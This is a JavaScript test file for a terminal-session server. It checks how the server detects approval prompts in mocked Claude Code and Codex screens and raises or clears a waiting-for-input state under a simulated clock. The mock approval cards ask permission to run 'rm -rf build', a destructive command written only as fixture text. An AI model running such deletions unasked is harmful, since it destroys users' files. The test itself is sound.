'use strict';
const { readCtmServerSource } = require('./helpers/ctm-server-source');

// Screen-only waits: a blocking prompt that only the terminal screen shows raises Needs you within 2.5 s and
// clears within 3 s, also while output keeps moving and also under host load shedding. server.js functions are sliced out of the source with stubs for their free identifiers (the house
// pattern of session-status-final-fix-a.test.js); the runtime bindings (scheduler included), the ledger, the wait-state
// classifier and the generation-scoped fingerprint map are the real modules. Time is a mock clock: `advance(ms)` runs the
// scheduler's timers in order and lets each evaluation settle. A chunk stamps lastPtyActivity itself (never back-dated).

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const { extractFunctionSource } = require('./helpers/source-slice');
const rt = require('../lib/session-status-runtime');
const { EVIDENCE } = require('../lib/session-status-ledger');
const { evaluateWaitState, shouldClearWaitCard, shouldSupersedeEscalation } = require('../lib/wait-state');
const { createGenerationScopedMap } = require('../lib/generation-scoped-map');
const { getStateDetector } = require('../workers/state-detectors');

// checkIdleNotify + its four private helpers were moved VERBATIM out of server.js into
// lib/idle-notify.js, where they read server.js bindings as `_deps.<name>`; append the module
// with that seam prefix stripped so slice() below still resolves against the moved bodies.
// Every assertion is unchanged.
const SERVER_SRC = require('./helpers/source-slice').readLogicalSource('packages/ctm/server.js')
  + '\n' + fs.readFileSync(path.join(__dirname, '..', 'lib', 'idle-notify.js'), 'utf8')
    .replace(/\b_deps\./g, '')
    .replace(/\nmodule\.exports = [\s\S]*$/, '');
const APPROVER_SRC = fs.readFileSync(path.join(__dirname, '..', 'server', 'approvals.js'), 'utf8');
const HEADLESS_SRC = require('./helpers/source-slice').readLogicalSource(require('node:path').resolve(path.join(__dirname, '..', 'lib', 'headless-term-service.js')));

function slice(name, sandbox) {
  const src = extractFunctionSource(SERVER_SRC, name, { kind: 'function' }).text;
  vm.runInContext(`${src}\nthis.${name} = ${name};`, sandbox);
  return sandbox[name];
}

// Frames of a synthetic mock provider TUI.
const W = 100;
const CLAUDE_CARD = ['● Bash(rm -rf build)', '╭' + '─'.repeat(W - 4) + '╮', '│ Bash command', '│   rm -rf build', '│ Do you want to proceed?', '│ ❯ 1. Yes', "│   2. Yes, and don't ask again for rm commands", '│   3. No, and tell Claude what to do differently (esc)', '╰' + '─'.repeat(W - 4) + '╯'];
const CLAUDE_COMPOSER = ['╭' + '─'.repeat(W - 4) + '╮', '│ >' + ' '.repeat(W - 7) + '│', '╰' + '─'.repeat(W - 4) + '╯', '  ? for shortcuts'];
const busyLine = (tick) => `✻ Thinking… (${Math.floor(tick / 3)}s · ↓ ${(3.9 + tick * 0.1).toFixed(1)}k tokens · esc to interrupt)`;
const cardFrame = () => CLAUDE_CARD.join('\n');
const cardOverSpinner = (tick) => [busyLine(tick), '', ...CLAUDE_CARD].join('\n');
const spinnerOnly = (tick) => [busyLine(tick), '', ...CLAUDE_COMPOSER].join('\n');
const proseAboveComposer = ['The doc says: Do you want to make this edit?', '  1. Yes', '  2. No', '', ...CLAUDE_COMPOSER].join('\n');
const CODEX_CARD = ['Would you like to run the following command?', '', '  $ rm -rf build', '', '› 1. Yes, proceed (y)', "  2. Yes, and don't ask again for commands that start with `rm` (p)", '  3. No, and tell Codex what to do differently (esc)', '', 'Press enter to confirm or esc to cancel'];

const T0 = 1_000_000;

// A world with the real bindings (scheduler on a mock clock) + a sandbox that runs the sliced server functions.
function world({ providerId = 'claude-code', shedding = false, others = 0 } = {}) {
  const diag = [];
  const broadcasts = [];
  const sessions = new Map();
  const waitFp = createGenerationScopedMap();
  const timers = [];
  const state = { viewport: cardFrame(), shedding, now: T0, fired: [], reads: 0, readFails: false, evals: [] };
  const session = {
    id: 's1', type: 'pty', ptyProcess: {}, cmd: providerId === 'codex' ? 'codex' : 'claude', _providerId: providerId,
    lastPtyActivity: T0 - 30_000, _launchPlanGeneration: 1,
  };
  sessions.set(session.id, session);
  for (let i = 0; i < others; i += 1) {
    sessions.set(`o${i}`, { id: `o${i}`, type: 'pty', ptyProcess: {}, _waitingForInput: true, _waitingForInputReason: 'approval', _launchPlanGeneration: 1, lastPtyActivity: T0 - 30_000 });
  }
  const sandbox = vm.createContext({
    console, Math, Promise, setTimeout, clearTimeout, sessions, session,
    Date: { now: () => state.now },
    _isLiveTerminalSession: (s) => !!s.ptyProcess,
    _hookApprovalPark: new Map(),
    _promptIntentPending: new Map(),
    RECONCILE_QUIET_MS: 1200, RECONCILE_STALE_IDLE_MS: 60000,
    _sessionLaunchGeneration: () => 1,
    _stampRaisedScreen: () => {}, // stuck-screen stamp (bookkeeping; not under test here)
    _getHeadlessViewportText: async () => {
      state.reads += 1;
      const frame = state.viewport;
      if (state.readBarrier) await state.readBarrier;
      if (state.readFails) throw new Error('viewport read timed out');
      return frame;
    },
    _providerActivelyGenerating: (_s, text) => /esc to interrupt/.test(String(text)) && /…/.test(String(text)),
    _providerIdFromCmd: () => providerId,
    evaluateWaitState, shouldClearWaitCard, shouldSupersedeEscalation,
    // The reconcile auto-answer asks the provider's own detector whether the LIVE screen
    // is the codex hook-consent menu (the same seam server.js already uses via S.getStateDetector).
    getStateDetector,
    stripAnsi: (x) => String(x),
    idleNotifyState: new Map(),
    _promptIntentEnabled: () => false,
    _resumeSummaryDefaultMode: () => 'ask',
    // The reconcile auto-answer resolves its mode through the remote-terminal part
    // (`remoteTerminal._resumeSummaryModeFor` / `_isUnattendedResumeSession`), names the composed
    // source keeps qualified. A bare `› 1. Yes` Codex card classifies as a live `choice`, so this
    // block is entered for the codex worlds here; without the stub the raise throws ReferenceError
    // and the waiting-for-input card never appears. 'ask' == never auto-answer, the earlier shape.
    remoteTerminal: { _resumeSummaryModeFor: () => 'ask', _isUnattendedResumeSession: () => false },
    _handleApprovalDetection: () => {},
    _markTerminalLifecycleChanged: () => {},
    _deriveApprovalBannerLabel: () => 'edit',
    recordSessionDiagnostic: (id, kind, payload) => diag.push({ id, kind, payload }),
    broadcastToAll: (m) => broadcasts.push(m),
    _settleShadowRuntimeApproval: () => {},
    publishApprovalAttention: () => {},
    _underTransientLoadSurge: () => state.shedding,
    buildSlicedPayloads: async (ids, fn) => ids.map((id) => fn(id)),
    _BROADCAST_BUILD_SLICE_MS: 8,
    _perfTracker: { runSyncProbed: (_n, fn) => fn() },
    autoApprovalBuffers: new Map(),
    statusRuntime: rt,
    terminalChoice: { extractTerminalChoice: () => null },
    promptIntent: {},
    restoreRuntime: { clearRestoreState: () => {} },
    _clearRestoreInterruption: () => {},
    telemetryReceiver: { hasAuthoritativeSource: () => false },
    _reconcileWaitStateSweepInFlight: false,
    // The one clearer `_clearWaitCard` (server/parts/30-wait-state.js) now marks the owner-ask outbox dirty, and the composed logical
    // source flattens `S.<field>` to the bare name. This world runs no outbox store — the same shape
    // as a machine with the owner-ask flag off — so the free identifier is null here; leaving it out
    // made every clear throw ReferenceError.
    ownerAskOutbox: null,
    // In server/parts/30-wait-state.js the reconcile raise stores its label through
    // `_setReconciledWaitLabel`, and every wait-clear site drops the inbox menu through
    // `_clearChoiceMenu`. Both are flat in the composed source, so the slice needs them named here --
    // leaving them out made the raise throw ReferenceError inside the scheduled evaluation, so the
    // waiting-for-input broadcast never went out and the raise looked like it had not happened.
    // This world's `terminalChoice.extractTerminalChoice` yields no menu, so the captured menu is
    // always null and the two stubs are what the real helpers do to the fields the assertions read.
    _detectDialogWait: () => null, // reconcile's generic-dialog read
    // Reconcile's ONE blocking-wait read — the generic dialog first, then the lane menu. This file evaluates reconcileSessionWaitState alone, so the
    // module-scope helper it reaches is stubbed the same way _detectDialogWait is.
    _blockingWaitFor: () => null,
    _setReconciledWaitLabel: (s, label) => { s._waitingForInputMessage = label || ''; s._waitingForInputChoice = null; },
    _clearChoiceMenu: (s) => { if (s) s._waitingForInputChoice = null; },
  });
  sandbox._waitStateGet = (id) => waitFp.get(id, 1);
  sandbox._waitStateSet = (id, _s, v) => waitFp.set(id, 1, v);
  sandbox._waitStateDelete = (id) => waitFp.deleteGeneration(id, 1);
  const b = rt.createBindings({
    getSession: (id) => sessions.get(id),
    providerIdForSession: () => providerId,
    recordDiagnostic: (id, kind, payload) => diag.push({ id, kind, payload }),
    markHeartbeatDirty: () => {}, wakeQueue: () => {}, detectorFor: () => getStateDetector(providerId), mouseProvoked: () => false,
    markTurnClosed: () => {}, broadcastList: () => {}, maybeAutoNudge: () => false, scheduleBackstop: () => {},
    stallDefaultMs: () => 600000, restoreStarting: () => false, isLiveTerminal: (s) => !!s.ptyProcess,
    hasPendingWake: () => false, fsp: null,
    dropWaitFingerprint: (s) => sandbox._waitStateDelete(s.id, s),
    clearWaitFields: (s) => sandbox._clearServerWaitingForInput(s.id, s),
    onVerdictStatus: (id, st) => { if (id === 's1') state.fired.push(st); },
    nowMs: () => state.now,
    reconcileQuietMs: () => 1200,
    setTimer: (fn, ms) => { const t = { fn, due: state.now + ms, live: true }; timers.push(t); return t; },
    clearTimer: (t) => { if (t) t.live = false; },
    isBlockingWaitReason: (r) => ['approval', 'choice', 'plan'].includes(String(r)),
    evaluateWait: (id, opts) => { state.evals.push({ id, at: state.now, ...opts }); return sandbox.reconcileSessionWaitState(id, opts); },
    probeIdle: () => {},
  });
  sandbox._statusBindings = b;
  // Reconcile and the wait-card clears route the label and inbox menu through these
  // helpers (server/parts/30-wait-state.js); the menu parser itself is pinned by owner-asks-choice.test.js.
  slice('_clearChoiceMenu', sandbox);
  slice('_setReconciledWaitLabel', sandbox);
  sandbox._captureChoiceMenu = () => null;
  sandbox._recordWaitCleared = b.recordWaitCleared;
  sandbox._clearServerWaitingForInput = (_id, s) => { b.recordWaitCleared(s, 'wait-cleared'); Object.assign(s, { _waitingForInput: false, _waitingForInputReason: '', _waitingForInputMessage: '', _waitingForInputAt: 0 }); };
  sandbox._statusLedgerVerdict = b.verdictFor;
  sandbox._markServerSessionTurnClosed = (s, ts, source) => {
    const ev = rt.closeEventForSource(source, { isBlockingWait: () => true });
    if (ev) b.recordEvidence(s, ev.kind, ts, source, ev.meta);
  };
  sandbox._markServerSessionTurnEvidence = (s, ts, source) => b.recordEvidence(s, EVIDENCE.AGENT_BUSY_LINE, ts, source);

  sandbox.reconcileSessionWaitState = slice('reconcileSessionWaitState', sandbox);
  slice('_clearWaitCard', sandbox);
  const resumed = slice('_markServerSessionResumedFromPty', sandbox);
  const sweep = slice('_runReconcileWaitStateSweep', sandbox);
  const bell = slice('_noteTerminalBell', sandbox);

  const flush = async () => { for (let i = 0; i < 6; i += 1) await new Promise((r) => setImmediate(r)); };
  // Runs every due timer in order up to now + ms, letting each evaluation settle before the next timer.
  async function advance(ms) {
    const end = state.now + ms;
    for (;;) {
      const next = timers.filter((t) => t.live && t.due <= end).sort((x, y) => x.due - y.due)[0];
      if (!next) break;
      next.live = false;
      state.now = Math.max(state.now, next.due);
      next.fn();
      await flush();
    }
    state.now = end;
    await flush();
  }
  // The PTY handler's relevant lines (lib/session-create/response.js): the chunk stamps lastPtyActivity itself, is fed to the
  // status classifier, and a busy chunk on a session with wait fields calls _markServerSessionResumedFromPty.
  const chunk = async (text, { busy = false } = {}) => {
    const waitingForInput = !!session._waitingForInput;
    session.lastPtyActivity = state.now;
    if (busy && waitingForInput) resumed('s1', session, 'claude-code-busy-status');
    b.recordPtyChunk(session, text, { now: state.now, waitingForInput });
    await flush();
  };
  const verdict = () => b.verdictFor(session, state.now).status;
  const startTurn = () => b.recordEvidence(session, EVIDENCE.AGENT_TURN_START, state.now - 40_000, 'hook-start');
  return { sandbox, session, b, diag, broadcasts, state, waitFp, sessions, timers, advance, chunk, sweep, bell, verdict, startTurn, flush };
}

// A frame chunk every `everyMs` (a repainting spinner) for `totalMs`; stops early once `until()` is true. Returns elapsed ms.
async function repaint(w, frameAt, { everyMs = 300, totalMs, busy = true, until }) {
  const started = w.state.now;
  let tick = 0;
  while (w.state.now - started < totalMs) {
    w.state.viewport = frameAt(tick);
    await w.chunk(frameAt(tick), { busy });
    if (until && until()) break;
    tick += 1;
    await w.advance(everyMs);
    if (until && until()) break;
  }
  return w.state.now - started;
}

// No PTY chunk accompanies adoption: the host already owns this complete screen.
const ADOPTED_CODEX_CARD = [
  'Would you like to run the following command?', '', 'Environment: local', '',
  'Reason: Check a local fixture receipt', '', "$ python3 - <<'PY'",
  'print("fixture-receipt")', 'PY', 'tail -n 8 /tmp/fixture.log', '',
  '› 1. Yes, proceed (y)', '  2. No, and tell Codex what to do differently (esc)', '',
  'Press enter to confirm or esc to cancel',
].join('\n');

test('adoption characterization: a no-output Codex terminal needs an explicit first observation', async () => {
  const w = world({ providerId: 'codex' });
  w.session.lastPtyActivity = 0;
  w.session.ptyProcess._adopted = true;
  w.state.viewport = ADOPTED_CODEX_CARD;
  const approvals = [];
  w.sandbox._handleApprovalDetection = (...args) => approvals.push(args);
  await w.sandbox.reconcileSessionWaitState(w.session.id);
  assert.equal(w.state.reads, 0, 'ordinary idle evaluation has no screen evidence after adoption');
  w.b.scheduleWaitEvaluation(w.session, 'adopted');
  await w.advance(5000);
  assert.ok(w.state.reads > 0);
  assert.equal(w.session._waitingForInputReason, 'approval');
  assert.ok(approvals.some((args) => args[0] === w.session.id && args[3] === 'reconcile'));
  assert.equal(w.session.lastPtyActivity, 0, 'observation is not fabricated PTY activity');
});

for (const [kind, frame] of [
  ['composer', '› Ask Codex to do anything\nGPT-6 high · /tmp/fixture\n? for shortcuts'],
  ['choice', 'Choose an approach?\n› 1. First approach\n  2. Second approach\nPress enter to confirm or esc to cancel'],
]) {
  test(`adoption characterization: ${kind} never enters approval detection`, async () => {
    const w = world({ providerId: 'codex' });
    w.session.lastPtyActivity = 0;
    w.session.ptyProcess._adopted = true;
    w.state.viewport = frame;
    let approvals = 0;
    w.sandbox._handleApprovalDetection = () => { approvals += 1; };
    w.b.scheduleWaitEvaluation(w.session, 'adopted');
    await w.advance(5000);
    assert.ok(w.state.reads > 0);
    assert.equal(approvals, 0);
    assert.equal(w.session._waitingForInputReason === 'approval', false);
  });
}

test('viewport observation rejects a stale expected owner before reading a replacement', async () => {
  const w = world();
  const replacement = { ...w.session };
  w.sessions.set(w.session.id, replacement);
  let reads = 0;
  const observed = await w.b.readWaitViewport(replacement, async () => { reads += 1; return cardFrame(); }, w.session);
  assert.equal(observed.read, 'obsolete');
  assert.equal(reads, 0, 'the replacement does not inherit a read requested for its predecessor');
});

test('viewport observation drops an obsolete frame before inspecting its contents', async () => {
  const w = world();
  let inspected = 0;
  const observed = await w.b.readWaitViewport(w.session, async () => {
    w.sessions.set(w.session.id, { ...w.session });
    return { trim() { inspected += 1; return ''; } };
  });
  assert.equal(observed.read, 'obsolete');
  assert.equal(inspected, 0, 'lost ownership is a barrier before processing the old response');
});

for (const [kind, branch] of [['empty', 'empty-viewport'], ['error', 'read-failed']]) {
  test(`viewport observation classifies an ${kind} read and preserves its diagnostic`, async () => {
    const w = world();
    w.state.viewport = ' \n ';
    w.state.readFails = kind === 'error';
    const read = async () => {
      if (w.state.readFails) throw new Error('fixture read failed');
      return w.state.viewport;
    };
    const observed = await w.b.readWaitViewport(w.session, read);
    assert.equal(observed.read, 'failed');
    assert.equal(observed.branch, branch);
    const result = await w.sandbox.reconcileSessionWaitState(w.session.id, { reason: 'adopted' });
    assert.equal(result.read, 'failed');
    assert.ok(w.diag.some((d) => d.kind === 'wait-reconcile-skip' && d.payload.branch === branch));
    assert.equal(w.broadcasts.length, 0);
  });
}

test('adopted terminal observation schedules the first live screen without output', async () => {
  const w = world({ providerId: 'codex', shedding: true });
  w.session.lastPtyActivity = 0;
  w.session.ptyProcess._adopted = true;
  w.state.viewport = ADOPTED_CODEX_CARD;
  assert.equal(typeof w.b.observeAdoptedTerminal, 'function');
  assert.equal(w.b.observeAdoptedTerminal(w.session), true);
  await w.advance(5000);
  assert.equal(w.session._waitingForInputReason, 'approval');
  assert.equal(w.session.lastPtyActivity, 0);
  assert.equal(w.diag.filter((d) => d.kind === 'adopted-terminal-observation-scheduled').length, 1);
});

test('adopted terminal observation leaves hook-owned approvals with their owner', async () => {
  const w = world();
  w.session.ptyProcess._adopted = true;
  w.session.lastPtyActivity = 0;
  w.sandbox._hookApprovalPark.set(w.session.id, {});
  assert.equal(w.b.observeAdoptedTerminal(w.session), true);
  await w.advance(5000);
  assert.equal(w.state.reads, 0);
  assert.equal(w.broadcasts.length, 0);
});

test('adoption viewport failures stop after three reads in either promise/timer order, then accept a fresh hint', async () => {
  for (const settleLead of [false, true]) {
    const w = world({ providerId: 'codex' });
    w.session.ptyProcess._adopted = true;
    w.session.lastPtyActivity = 0;
    w.state.readFails = true;
    assert.equal(w.b.observeAdoptedTerminal(w.session), true);
    if (settleLead) await w.flush();
    await w.advance(10_000);
    assert.equal(w.state.reads, 3, `lead settled before timers: ${settleLead}`);
    assert.equal(w.diag.filter((d) => d.kind === 'wait-eval-read-failed').length, 1);
    await w.advance(10_000);
    assert.equal(w.state.reads, 3);
    w.state.readFails = false;
    w.state.viewport = ADOPTED_CODEX_CARD;
    w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
    await w.flush();
    await w.advance(5000);
    assert.equal(w.session._waitingForInputReason, 'approval', 'a later real hint starts a fresh observation');
  }
});

test('adopted terminal observation rejects noncurrent and ineligible owners', async () => {
  const w = world();
  w.session.ptyProcess._adopted = true;
  assert.equal(typeof w.b.observeAdoptedTerminal, 'function');
  for (const overrides of [
    { type: 'memda' }, { _exited: true }, { _intentionalKill: true },
    { ptyProcess: null }, { ptyProcess: {} },
  ]) {
    const candidate = { ...w.session, ...overrides };
    w.sessions.set(candidate.id, candidate);
    assert.equal(w.b.observeAdoptedTerminal(candidate), false);
  }
  w.sessions.set(w.session.id, { ...w.session });
  assert.equal(w.b.observeAdoptedTerminal(w.session), false);
  assert.equal(w.b.observeAdoptedTerminal(null), false);
  await w.advance(5000);
  assert.equal(w.state.reads, 0);
});

test('reconciliation revalidates the owner after the observation promise completes', async () => {
  const w = world({ providerId: 'codex' });
  w.state.viewport = ADOPTED_CODEX_CARD;
  const read = w.b.readWaitViewport;
  w.b.readWaitViewport = async (...args) => {
    const observed = await read(...args);
    w.sessions.set(w.session.id, { ...w.session });
    return observed;
  };
  const result = await w.sandbox.reconcileSessionWaitState(w.session.id, { reason: 'adopted' });
  assert.equal(result.raised, false);
  assert.equal(w.broadcasts.length, 0);
  assert.equal(w.session._waitingForInput, undefined);
});

for (const disposition of ['replace', 'exit', 'kill']) {
  test(`wait reconciliation drops an obsolete ${disposition} owner after the viewport await`, async () => {
    const w = world({ providerId: 'codex' });
    w.state.viewport = ADOPTED_CODEX_CARD;
    let release;
    w.state.readBarrier = new Promise((resolve) => { release = resolve; });
    const pending = w.sandbox.reconcileSessionWaitState(w.session.id, { reason: 'adopted' });
    assert.equal(w.state.reads, 1);
    if (disposition === 'replace') w.sessions.set(w.session.id, { ...w.session });
    else if (disposition === 'exit') w.session._exited = true;
    else w.session._intentionalKill = true;
    release();
    const result = await pending;
    assert.equal(result.raised, false);
    assert.equal(w.broadcasts.length, 0);
    assert.equal(w.session._waitingForInput, undefined);
  });
}

test('a scheduled old owner cannot read a replacement or retry its failed read', async () => {
  const w = world({ providerId: 'codex' });
  w.session.ptyProcess._adopted = true;
  w.state.readFails = true;
  let release;
  w.state.readBarrier = new Promise((resolve) => { release = resolve; });
  w.b.scheduleWaitEvaluation(w.session, 'adopted');
  assert.equal(w.state.reads, 1);
  const replacement = { ...w.session, _waitEval: undefined };
  w.sessions.set(w.session.id, replacement);
  release();
  await w.flush();
  await w.advance(10_000);
  assert.equal(w.state.reads, 1);
  assert.equal(w.diag.filter((d) => d.kind === 'wait-eval-read-failed').length, 0);
  const stale = await w.sandbox.reconcileSessionWaitState(w.session.id, {
    reason: 'adopted', expectedSession: w.session,
  });
  assert.equal(stale.raised, false);
  assert.equal(w.state.reads, 1, 'expected owner rejected before reading replacement');
});

test('adoption observations retain the four-reader cap and let current queued owners progress', async () => {
  const w = world({ providerId: 'codex' });
  assert.equal(typeof w.b.observeAdoptedTerminal, 'function');
  const pending = new Map();
  const started = [];
  let active = 0;
  let peak = 0;
  w.sandbox._getHeadlessViewportText = (id) => {
    started.push(id); active += 1; peak = Math.max(peak, active);
    return new Promise((resolve) => pending.set(id, () => { active -= 1; resolve(''); }));
  };
  const adopted = Array.from({ length: 6 }, (_, i) => ({
    id: `adopted-${i}`, type: 'pty', ptyProcess: { _adopted: true }, lastPtyActivity: 0,
  }));
  for (const session of adopted) {
    w.sessions.set(session.id, session);
    w.b.observeAdoptedTerminal(session);
    w.b.observeAdoptedTerminal(session); // coalesced, not another concurrent reader
  }
  assert.equal(started.length, 4);
  w.sessions.set(adopted[4].id, { ...adopted[4], _waitEval: undefined });
  pending.get(adopted[0].id)();
  await w.flush();
  assert.equal(started.includes(adopted[4].id), false);
  assert.equal(started.includes(adopted[5].id), true);
  assert.equal(peak, 4);
  for (const session of adopted) w.b.cancelWaitEvaluations(session);
  for (const [id, finish] of pending) if (id !== adopted[0].id) finish();
  await w.flush();
  await w.advance(10_000);
  assert.equal(started.length, 5, 'cancelled and obsolete owners start no trailing reads');
});

test('an approval card with no bell, on a session whose approver stands down, under forced shedding, raises needs_you within 2500 ms of the chunk', async () => {
  const w = world({ shedding: true });
  w.startTurn();
  w.state.viewport = cardFrame();
  const chunkAt = w.state.now;
  await w.chunk(cardFrame(), { busy: false });
  // The worker's approval hint reaches the server; _handleApprovalDetection's first statement asks for an evaluation.
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  await w.flush();
  assert.notEqual(w.verdict(), 'needs_you', 'the first sighting of a moving frame alone does not raise');
  for (let i = 0; i < 10 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
  assert.equal(w.verdict(), 'needs_you');
  assert.ok(w.state.now - chunkAt <= 2500, `raised ${w.state.now - chunkAt} ms after the chunk`);
  assert.equal(w.session._waitingForInputReason, 'approval');
  assert.equal(w.broadcasts.filter((m) => m.type === 'waiting-for-input').length, 1);
  assert.equal(w.diag.filter((d) => d.kind === 'status-waiting').length, 1);
});

test('a Codex approval card with no bell, under forced shedding, raises needs_you the same way', async () => {
  const w = world({ providerId: 'codex', shedding: true });
  w.startTurn();
  w.state.viewport = CODEX_CARD.join('\n');
  await w.chunk(w.state.viewport, { busy: false });
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  for (let i = 0; i < 10 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
  assert.equal(w.verdict(), 'needs_you');
});

test('a card repainted with a spinner line every 300 ms from a cold start raises within 2500 ms, one waiting-for-input on the bus', async () => {
  const w = world({ shedding: true });
  w.startTurn();
  let hinted = false;
  const elapsed = await repaint(w, (tick) => {
    if (!hinted) { hinted = true; w.b.scheduleWaitEvaluation(w.session, 'approval-hint'); } // the card's first chunk carries the approval hint
    return cardOverSpinner(tick);
  }, { totalMs: 6000, until: () => w.verdict() === 'needs_you' });
  assert.equal(w.verdict(), 'needs_you');
  // `elapsed` is simulated milliseconds: repaint() advances the world's injected clock (world(): Date.now,
  // nowMs and setTimer all read state.now) and never reads wall time, so the 2.5 s window is a deterministic
  // production property, not a load-sensitive budget.
  assert.ok(elapsed <= 2500, `raised after ${elapsed} ms`); /* fake-clock: elapsed is simulated state.now, advanced by advance()/repaint() */
  await repaint(w, cardOverSpinner, { totalMs: 3000 });
  assert.equal(w.verdict(), 'needs_you', 'and stays raised while the spinner keeps painting');
  assert.equal(w.state.fired.filter((x) => x === 'needs_you').length, 1, 'one bus waiting_input');
  assert.equal(w.broadcasts.filter((m) => m.type === 'waiting-for-input').length, 1, 'one alert-sound message');
  assert.equal(w.diag.filter((d) => d.kind === 'status-wait-reraised').length, 0);
});

test('a held card replaced by a repainting spinner with no input clears within 3000 ms under forced shedding with 40 other sessions holding waits', async () => {
  const w = world({ shedding: true, others: 40 });
  w.startTurn();
  w.state.viewport = cardFrame();
  await w.chunk(cardFrame(), { busy: false });
  await w.sweep(); // no hint at all: the shed sweep is the only reader and it picks at most 4 of the 41 sessions
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  for (let i = 0; i < 12 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
  assert.equal(w.verdict(), 'needs_you', 'raised first');
  w.state.now += 5000; // the card sits, quiet
  const clearStart = w.state.now;
  const elapsed = await repaint(w, spinnerOnly, { totalMs: 6000, until: () => w.verdict() !== 'needs_you' });
  assert.notEqual(w.verdict(), 'needs_you');
  assert.ok(w.state.now - clearStart <= 3000, `cleared after ${w.state.now - clearStart} ms (elapsed ${elapsed})`);
  assert.equal(w.session._waitingForInput, false);
});

test('one torn frame that shows a card for a single evaluation does not raise; one that hides a held card for a single evaluation does not clear', async () => {
  const w = world();
  w.startTurn();
  // Torn frame shows the card once, then the spinner-only frame: no raise.
  w.state.viewport = cardOverSpinner(0);
  await w.chunk(cardOverSpinner(0));
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  await w.flush();
  w.state.viewport = spinnerOnly(1);
  await w.chunk(spinnerOnly(1));
  await w.advance(4000);
  assert.notEqual(w.verdict(), 'needs_you');
  assert.equal(w.session._waitingForInput === true, false);
  // Raise for real, then a torn frame hides the card once: still held.
  w.state.viewport = cardFrame();
  w.state.now += 5000;
  await w.chunk(cardFrame(), { busy: false });
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  for (let i = 0; i < 12 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
  assert.equal(w.verdict(), 'needs_you');
  w.state.now += 5000;
  w.state.viewport = spinnerOnly(2);
  await w.chunk(spinnerOnly(2));
  await w.advance(100);
  w.state.viewport = cardOverSpinner(3); // the very next read shows the card again: the absent count restarts
  await w.advance(1500);
  assert.equal(w.verdict(), 'needs_you', 'one absent evaluation did not clear');
  assert.equal(w.session._waitingForInput, true);
});

test('agent prose that contains approval-shaped text above a bare composer does not raise on a moving frame', async () => {
  const w = world();
  w.startTurn();
  assert.equal(evaluateWaitState({ providerId: 'claude-code', viewportText: proseAboveComposer }).kind, 'finished', 'the classifier sees the composer below the quoted options');
  w.state.viewport = proseAboveComposer;
  for (let i = 0; i < 8; i += 1) { // output keeps moving; every chunk is a wait-held-output style hint and an approval-shaped hint
    await w.chunk(proseAboveComposer);
    w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
    await w.advance(400);
  }
  assert.ok(w.state.evals.length > 0, 'it was evaluated');
  assert.notEqual(w.verdict(), 'needs_you');
  assert.equal(w.session._waitingForInput === true, false);
  assert.equal(w.broadcasts.filter((m) => m.type === 'waiting-for-input').length, 0);
});

test('a viewer-provoked hint starts no lead evaluation; exactly one settled evaluation follows at quiet window + 100 ms', async () => {
  const w = world();
  w.startTurn();
  w.session._lastViewerProvokeAt = w.state.now - 100; // an attach / keyframe / resize just happened
  w.state.viewport = spinnerOnly(0);
  await w.chunk(spinnerOnly(0), { busy: false });
  const hintAt = w.state.now;
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  w.b.scheduleWaitEvaluation(w.session, 'wait-held-output');
  assert.equal(w.state.evals.length, 0, 'no evaluation at +0 ms');
  await w.advance(1299);
  assert.equal(w.state.evals.length, 0);
  await w.advance(1);
  assert.equal(w.state.evals.length, 1);
  assert.equal(w.state.evals[0].moving, false, 'a settled read, never a lead');
  assert.equal(w.state.evals[0].at - hintAt, 1300);
  await w.advance(5000);
  assert.equal(w.state.evals.filter((e) => e.moving).length, 0, 'no moving:true evaluation from these hints');
});

test('a viewer-provoked bell with a card on screen raises needs_you within 1500 ms', async () => {
  const w = world({ shedding: true });
  w.startTurn();
  w.session._lastViewerProvokeAt = w.state.now - 100;
  w.state.viewport = cardFrame();
  const chunkAt = w.state.now;
  await w.chunk(cardFrame(), { busy: false });
  w.bell('s1', w.session, `${cardFrame()}\x07`);
  for (let i = 0; i < 6 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
  assert.equal(w.verdict(), 'needs_you');
  assert.ok(w.state.now - chunkAt <= 1500, `raised ${w.state.now - chunkAt} ms after the bell`);
});

test('a viewer-provoked repaint while a card is held and still on screen does not clear the wait', async () => {
  const w = world();
  w.startTurn();
  w.state.viewport = cardFrame();
  await w.chunk(cardFrame(), { busy: false });
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  for (let i = 0; i < 12 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
  assert.equal(w.verdict(), 'needs_you');
  w.state.now += 5000;
  w.session._lastViewerProvokeAt = w.state.now; // the user attaches: a repaint of the same card
  await w.chunk(cardFrame(), { busy: true });
  w.b.scheduleWaitEvaluation(w.session, 'wait-held-output');
  await w.advance(4000);
  assert.ok(w.state.evals.some((e) => e.moving === false), 'the trail read ran');
  assert.equal(w.verdict(), 'needs_you');
  assert.equal(w.session._waitingForInput, true);
});

test('three failed reads record one wait-eval-read-failed and stop', async () => {
  const w = world();
  w.startTurn();
  w.state.readFails = true;
  await w.chunk(cardFrame(), { busy: false });
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  await w.advance(10_000);
  assert.equal(w.state.reads, 3, 'the initial read and two retries, 1 s apart');
  const failed = w.diag.filter((d) => d.kind === 'wait-eval-read-failed');
  assert.equal(failed.length, 1);
  assert.equal(failed[0].id, 's1');
  await w.advance(10_000);
  assert.equal(w.state.reads, 3, 'and stops');
  assert.equal(w.diag.filter((d) => d.kind === 'wait-eval-read-failed').length, 1);
});

test('a bell with a card still raises within 1500 ms (bell timer replaced by the scheduler)', async () => {
  const w = world({ shedding: true });
  w.startTurn();
  w.state.viewport = cardFrame();
  const chunkAt = w.state.now;
  await w.chunk(cardFrame(), { busy: false });
  w.bell('s1', w.session, `${cardFrame()}\x07`);
  for (let i = 0; i < 6 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
